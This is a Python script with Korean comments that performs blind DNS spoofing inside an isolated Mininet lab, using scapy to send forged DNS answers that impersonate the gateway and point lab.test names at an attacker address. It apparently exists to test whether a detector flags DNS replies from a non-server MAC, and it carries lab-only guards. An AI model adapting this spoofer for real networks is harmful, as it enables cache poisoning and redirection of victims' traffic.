"""DNS 스푸핑 (w03) — 격리 실험용.

공격자가 정상 DNS 서버(게이트웨이)의 IP를 출발지로 위조한 DNS 응답을 피해자에게 보냅니다.
"www.lab.test는 10.0.0.4(공격자)다"라는 거짓 답입니다.

스위치 망에서는 공격자가 피해자의 질의를 볼 수 없으므로 질의 번호(txid)와 포트를 찍어서 보냅니다
(blind spoofing). 이 스크립트는 위조 응답을 보내기만 하고, 피해자의 캐시가 실제로 오염됐는지는
확인하지 않습니다. 탐지기가 "DNS 서버가 아닌 MAC이 보낸 DNS 응답"을 잡는지 보는 것이 목적입니다.

run.py가 Mininet 공격자 호스트 안에서 실행합니다. 직접 실행은 labguard가 막습니다.
"""

from __future__ import annotations

import argparse
import random
import time

from env.attacks.labguard import require_lab
from env.hosts import GATEWAY_IP, HOSTS

NAMES = ("www.lab.test", "a.lab.test", "b.lab.test", "c.lab.test")


def mac_of(ip: str) -> str:
    """실험망 호스트의 MAC. 목록에 없는 주소는 거부(실험망 밖으로 보내지 않음)."""
    for h in HOSTS:
        if h.ip == ip:
            return h.mac
    raise SystemExit(f"실험망 호스트가 아님: {ip}")


def build(my_mac: str, victim_ip: str, server_ip: str, fake_ip: str, rnd: random.Random):
    from scapy.all import DNS, DNSQR, DNSRR, IP, UDP, Ether
    name = rnd.choice(NAMES)
    return (Ether(src=my_mac, dst=mac_of(victim_ip))
            / IP(src=server_ip, dst=victim_ip)
            / UDP(sport=53, dport=rnd.randint(1024, 65535))
            / DNS(id=rnd.randint(0, 65535), qr=1, aa=1, qd=DNSQR(qname=name),
                  an=DNSRR(rrname=name, ttl=300, rdata=fake_ip)))


def run(iface: str, victim_ip: str, server_ip: str, fake_ip: str,
        rate: float, duration: float, seed: int | None) -> None:
    from scapy.all import get_if_hwaddr, sendp
    my_mac = get_if_hwaddr(iface)
    rnd = random.Random(seed)
    end, sent = time.time() + duration, 0
    while time.time() < end:
        sendp(build(my_mac, victim_ip, server_ip, fake_ip, rnd), iface=iface, verbose=False)
        sent += 1
        time.sleep(1.0 / rate)
    print(f"dns_spoof 끝: 위조 응답 {sent}개 (victim={victim_ip}, 위조 서버={server_ip})")


def main() -> None:
    require_lab()
    p = argparse.ArgumentParser(description="DNS 스푸핑 (격리 실험용)")
    p.add_argument("--iface", required=True)
    p.add_argument("--victim-ip", required=True)
    p.add_argument("--server-ip", default=GATEWAY_IP, help="사칭할 DNS 서버 IP")
    p.add_argument("--fake-ip", default="10.0.0.4", help="거짓 답으로 넣을 IP")
    p.add_argument("--rate", type=float, default=10.0, help="초당 위조 응답 수")
    p.add_argument("--duration", type=float, default=30.0)
    p.add_argument("--seed", type=int, default=None)
    a = p.parse_args()
    if a.rate <= 0:
        p.error("--rate 는 0보다 커야 합니다")
    run(a.iface, a.victim_ip, a.server_ip, a.fake_ip, a.rate, a.duration, a.seed)


if __name__ == "__main__":
    main()
